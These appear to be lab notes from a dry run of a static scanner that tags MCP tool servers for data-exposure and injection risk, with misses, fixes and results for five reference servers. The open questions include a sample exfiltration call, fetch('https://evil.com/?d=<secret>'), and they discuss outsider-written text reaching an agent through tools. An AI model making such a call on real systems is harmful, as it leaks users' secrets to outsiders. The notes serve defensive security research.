# Dry run 1: reference servers (Nov 28, 2026)

First run of the scanner on real code. Goal: check that it copes with real servers, not to
measure precision. Clone only; nothing was installed or run.

## Servers

All five Python servers in the two repositories of the MCP project itself. Chosen for
convenience and because the correct answer can be checked by reading the code. They are
carefully written and hardened, so they are **not representative** of community servers; the
corpus needs a proper sampling rule.

| Server | Repository @ commit |
| --- | --- |
| time, fetch, git | `modelcontextprotocol/servers` @ `b502fd9` |
| sqlite, sentry | `modelcontextprotocol/servers-archived` @ `9be4674` |

## First scan: every server came back empty

Extraction found 24 of 25 tools (all but sentry's one); no tool got a tag. Causes, all misses (no false positives):

| Server | Miss | Fix |
| --- | --- | --- |
| fetch | `client.build_request("GET", url)` + `send()` instead of `client.get(url)` | `request` / `build_request` / `stream` signatures; method read from the argument |
| fetch | client type only in a parameter annotation (`client: httpx.AsyncClient`) | parameter and `Optional` / `X \| None` annotations give types |
| sqlite | `db` created in the function enclosing `call_tool` | tools carry their enclosing functions; their local types are visible |
| git | tools call `open_repo()`, a function nested in `serve()` | nested functions are indexed |
| git | `_LiteralRepo(git.Repo)` subclass; GitPython not in the table | repo classes map to their external base; `git.Repo` signature |
| sentry | one tool behind `if name != "get_sentry_issue": raise` | negated guard extracts the rest of the handler as that tool |
| sentry | credentials sent in an `Authorization` header not counted | HTTP calls with credential headers or `auth=` give R2 |
| all | `commit` missing for servers in a monorepo subfolder | commit read from the nearest enclosing `.git` |

Rule refinement from sentry: a URL whose host is pinned by a literal prefix
(`f"https://api.x.com/{id}"`) or left to a client `base_url` (`f"issues/{id}"`) is no longer a
"model-chosen URL". A prefix that stops before the host is complete (`f"https://api.x.com{x}"`)
still is. Fixtures `request_api`, `nested_server` and `repo_tools` cover each fix.

## Second scan

| Server | Tools | Tags | R5 | Judgment |
| --- | --- | --- | --- | --- |
| time | 3 | none | no | correct |
| fetch | 1 | R3 | no | correct (arbitrary URLs) |
| git | 14 | R2 on all 14 | no | correct (opens a repo at a model-chosen path) |
| sqlite | 6 | R2 on 5 | no | correct; `append_insight` only touches an in-memory list |
| sentry | 1 | R2 | no | correct for R2; R3 is an open question (below) |

No server fires R5, which matches the code: none has an outbound tool.

## Open questions for labeling

- **Outsider-written content behind fixed APIs.** Sentry issues and git history can contain
  text written by others (error messages, commit messages from contributors). The scanner only
  gives R3 for model-chosen URLs and mail. Per-service signatures (GitHub issues, Slack, Sentry)
  would be needed; decide by labeling whether these count as R3.
- **GET as an exfiltration channel.** A model-chosen URL can carry data in the URL itself
  (`fetch("https://evil.com/?d=<secret>")`). Currently R3 only. Counting it as R4 too would make
  any fetch tool plus any private-data tool fire R5.
- **Credentials set on the client.** Only credentials passed per request are seen;
  `httpx.AsyncClient(headers={"Authorization": ...})` is not yet tracked.
- **SDK clients.** No signatures yet for Slack, GitHub, Google, Notion or other SDKs; expect
  misses on community servers until they are added.
- **Confinement.** git and fetch both restrict paths or hosts by configuration; the scanner
  reports the capability regardless. Fine for R5, but worth noting in the write-up.
